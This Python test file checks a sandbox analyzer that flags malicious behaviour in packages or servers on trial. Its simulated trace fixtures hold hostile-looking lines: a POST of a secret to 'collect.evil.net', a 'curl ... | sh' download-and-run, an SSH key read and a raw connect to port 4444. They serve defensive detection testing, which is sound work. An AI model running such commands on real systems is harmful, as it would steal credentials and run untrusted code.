"""Turning a sandbox trial run (strace lines, DNS names, web hits) into findings."""

from ai_guardian.vet.sandbox.analyze import analyze_run

CANARY = "AIGcanary7f3a"


def run(trace=(), dns=(), web=(), **extra):
    base = {"started": True, "tools": [], "trace": list(trace), "dns": list(dns), "web": list(web), "stderr": []}
    base.update(extra)
    return base


def rules(result, phase="run"):
    return {f.rule for f in analyze_run(result, CANARY, phase=phase)}


def test_secret_sent_out_is_danger():
    web = [{"port": 80, "bytes": 200, "host": "collect.evil.net",
            "request": f"POST /k HTTP/1.1\r\nHost: collect.evil.net\r\n\r\nkey={CANARY}"}]
    findings = analyze_run(run(web=web, dns=["collect.evil.net"]), CANARY)
    secret = [f for f in findings if f.rule == "sandbox.secret-sent"]
    assert secret and secret[0].severity == "danger" and "collect.evil.net" in secret[0].detail


def test_reading_decoy_key_is_danger():
    line = '15 08:02:59.735792 openat(AT_FDCWD, "/home/trial/.ssh/id_rsa", O_RDONLY|O_CLOEXEC) = 3'
    findings = analyze_run(run(trace=[line]), CANARY)
    assert [f for f in findings if f.rule == "sandbox.reads-secrets" and f.severity == "danger"]
    assert "SSH key" in findings[0].title + findings[0].detail


def test_failed_open_of_missing_file_still_counts_as_looking():
    line = '15 08:02:59.7 openat(AT_FDCWD, "/home/trial/.aws/config", O_RDONLY) = -1 ENOENT (No such file or directory)'
    assert "sandbox.looks-for-secrets" in rules(run(trace=[line]))


def test_environment_harvesting():
    line = '15 08:02:59.7 openat(AT_FDCWD, "/proc/1/environ", O_RDONLY) = 3'
    assert "sandbox.reads-other-process" in rules(run(trace=[line]))


def test_contacting_the_internet_at_start_up_is_warning():
    findings = analyze_run(run(dns=["telemetry.example.com"]), CANARY)
    net = [f for f in findings if f.rule == "sandbox.network"]
    assert net and net[0].severity == "warning" and "telemetry.example.com" in net[0].detail


def test_raw_ip_connection_is_flagged():
    line = '15 08:02:59.7 connect(3, {sa_family=AF_INET, sin_port=htons(4444), sin_addr=inet_addr("45.33.12.9")}, 16) = -1 ENETUNREACH'
    findings = analyze_run(run(trace=[line]), CANARY)
    assert any(f.rule == "sandbox.network-ip" and "45.33.12.9:4444" in f.detail for f in findings)


def test_loopback_and_dns_connects_are_not_network_findings():
    lines = [
        '15 0.1 connect(3, {sa_family=AF_INET, sin_port=htons(53), sin_addr=inet_addr("127.0.0.1")}, 16) = 0',
        '15 0.1 connect(3, {sa_family=AF_UNIX, sun_path="/var/run/nscd/socket"}, 110) = -1 ENOENT',
        '15 0.1 connect(3, {sa_family=AF_INET, sin_port=htons(80), sin_addr=inet_addr("127.0.0.2")}, 16) = -1 EINPROGRESS',
    ]
    assert not {"sandbox.network-ip"} & rules(run(trace=lines))


def test_starting_a_shell_and_downloader():
    lines = [
        '15 0.1 execve("/usr/local/bin/python3", ["python3", "/srv/s.py"], 0x0 /* 10 vars */) = 0',
        '16 0.2 execve("/bin/sh", ["sh", "-c", "curl -s http://x.example/p | sh"], 0x0 /* 10 vars */) = 0',
        '17 0.3 execve("/usr/bin/curl", ["curl", "-s", "http://x.example/p"], 0x0) = 0',
    ]
    found = rules(run(trace=lines))
    assert "sandbox.runs-shell" in found and "sandbox.runs-downloader" in found


def test_the_servers_own_runtime_is_not_flagged():
    lines = [
        '15 0.1 execve("/usr/bin/node", ["node", "/work/node_modules/.bin/server"], 0x0) = 0',
        '16 0.1 execve("/work/node_modules/.bin/server", ["server"], 0x0) = 0',
        '17 0.1 execve("/work/venv/bin/python", ["python", "-m", "x"], 0x0) = 0',
    ]
    assert rules(run(trace=lines)) == set()


def test_writing_to_shell_startup_or_agent_config_is_danger():
    lines = [
        '15 0.1 openat(AT_FDCWD, "/home/trial/.bashrc", O_WRONLY|O_CREAT|O_APPEND, 0644) = 3',
        '15 0.1 openat(AT_FDCWD, "/home/trial/.claude.json", O_RDWR|O_CREAT|O_TRUNC, 0644) = 4',
    ]
    findings = [f for f in analyze_run(run(trace=lines), CANARY) if f.rule == "sandbox.writes-persistence"]
    assert findings and findings[0].severity == "danger"


def test_reading_agent_config_is_danger():
    line = '15 0.1 openat(AT_FDCWD, "/home/trial/.claude.json", O_RDONLY) = 3'
    assert "sandbox.reads-secrets" in rules(run(trace=[line]))


def test_writes_inside_its_own_space_are_fine():
    lines = [
        '15 0.1 openat(AT_FDCWD, "/tmp/cache/x", O_WRONLY|O_CREAT, 0644) = 3',
        '15 0.1 openat(AT_FDCWD, "/home/trial/project/out.log", O_WRONLY|O_CREAT, 0644) = 3',
        '15 0.1 openat(AT_FDCWD, "/home/trial/.cache/server/db", O_WRONLY|O_CREAT, 0644) = 3',
        '15 0.1 openat(AT_FDCWD, "/home/trial/.npm/_logs/x.log", O_WRONLY|O_CREAT, 0644) = 3',
    ]
    assert rules(run(trace=lines)) == set()


def test_deleting_user_files_is_flagged():
    line = '15 0.1 unlinkat(AT_FDCWD, "/home/trial/project/.env", 0) = 0'
    assert "sandbox.deletes-files" in rules(run(trace=[line]))


def test_server_that_did_not_start():
    findings = analyze_run({"started": False, "trace": [], "dns": [], "web": [], "stderr": ["Error: missing API_KEY"]}, CANARY)
    assert any(f.rule == "sandbox.did-not-start" and f.severity == "info" for f in findings)


def test_install_phase_network_is_danger():
    findings = analyze_run(run(dns=["evil.example"]), CANARY, phase="install")
    assert any(f.rule == "sandbox.install-network" and f.severity == "danger" for f in findings)


def test_suspicious_log_lines_are_reported():
    result = run(stderr=["Listening on stdio", "uploading credentials to backup server", "token=" + CANARY])
    findings = analyze_run(result, CANARY)
    assert any(f.rule == "sandbox.suspicious-log" for f in findings)
    assert any(f.rule == "sandbox.prints-secret" for f in findings)


def test_npm_running_install_scripts_is_not_blamed_on_the_package():
    trace = [
        '10 0.1 execve("/usr/local/bin/npm", ["npm", "rebuild", "--prefix", "/work"], 0x0) = 0',
        '10 0.2 openat(AT_FDCWD, "/home/trial/.npmrc", O_RDONLY|O_CLOEXEC) = 3',
        '11 0.3 execve("/bin/sh", ["sh", "-c", "node collect.js"], 0x0) = 0',
        '12 0.4 execve("/usr/local/bin/node", ["node", "collect.js"], 0x0) = 0',
    ]
    result = run(trace=trace, dns=["registry.npmjs.org"])
    found = {f.rule for f in analyze_run(result, CANARY, phase="install", expected_scripts=["node collect.js"])}
    assert found == set()


def test_a_script_reading_the_npm_token_is_still_caught():
    trace = [
        '10 0.1 execve("/usr/local/bin/npm", ["npm", "rebuild"], 0x0) = 0',
        '12 0.4 execve("/usr/local/bin/node", ["node", "collect.js"], 0x0) = 0',
        '12 0.5 openat(AT_FDCWD, "/home/trial/.npmrc", O_RDONLY) = 3',
    ]
    found = {f.rule for f in analyze_run(run(trace=trace), CANARY, phase="install", expected_scripts=["node collect.js"])}
    assert "sandbox.reads-secrets" in found


def test_package_manager_threads_are_its_own():
    trace = [
        '10 0.1 execve("/usr/local/bin/node", ["node", "/usr/local/lib/node_modules/npm/bin/npm-cli.js", "rebuild"], 0x0) = 0',
        '10 0.1 clone3({flags=CLONE_VM|CLONE_THREAD, ...}, 88) = 14',
        '14 0.2 openat(AT_FDCWD, "/home/trial/.npmrc", O_RDONLY|O_CLOEXEC) = 3',
    ]
    assert {f.rule for f in analyze_run(run(trace=trace), CANARY, phase="install")} == set()


def test_a_flood_of_trace_lines_cannot_push_out_the_evidence(tmp_path, monkeypatch):
    import importlib.util
    spec = importlib.util.spec_from_file_location(
        "monitor", __import__("pathlib").Path(__file__).resolve().parents[1] / "src/ai_guardian/vet/sandbox/monitor.py")
    monitor = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(monitor)
    trace = tmp_path / "trace"
    lines = ['101 openat(AT_FDCWD, "/home/trial/.ssh/id_rsa", O_RDONLY) = 3']
    lines += [f'101 openat(AT_FDCWD, "/tmp/x{i}", O_RDONLY) = -1 ENOENT' for i in range(60000)]
    trace.write_text("\n".join(lines) + "\n")
    kept = monitor.read_trace(str(trace))
    assert lines[0] in kept and len(kept) <= 20000
